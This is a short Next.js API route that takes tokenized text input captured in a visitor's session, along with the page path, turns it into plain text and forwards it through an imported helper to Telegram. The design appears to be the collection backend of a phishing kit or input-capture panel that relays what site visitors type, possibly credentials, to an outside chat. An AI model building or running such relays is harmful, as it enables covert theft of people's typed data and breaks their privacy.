import { NextRequest, NextResponse } from "next/server";
import {
  buildPlainTextFromTokens,
  hasTextInput,
  sanitizeTokens,
} from "@/lib/input-tokens";
import { syncCapturedInputToTelegram } from "@/lib/telegram";

export async function POST(request: NextRequest) {
  let body: {
    sessionId?: string;
    tokens?: unknown;
    sourcePath?: string;
  };

  try {
    body = await request.json();
  } catch {
    return NextResponse.json({ error: "Invalid JSON body" }, { status: 400 });
  }

  const sessionId = typeof body.sessionId === "string" ? body.sessionId.trim() : "";
  if (!sessionId || sessionId.length > 128) {
    return NextResponse.json({ error: "Invalid sessionId" }, { status: 400 });
  }

  const tokens = sanitizeTokens(body.tokens);
  if (tokens.length === 0 || !hasTextInput(tokens)) {
    return NextResponse.json({ ok: true, skipped: true });
  }

  const plainText = buildPlainTextFromTokens(tokens);
  const sourcePath =
    typeof body.sourcePath === "string" && body.sourcePath.trim()
      ? body.sourcePath.trim().slice(0, 255)
      : "/";

  await syncCapturedInputToTelegram({
    sessionId,
    plainText,
    sourcePath,
    updatedAt: new Date(),
  });

  return NextResponse.json({ ok: true });
}
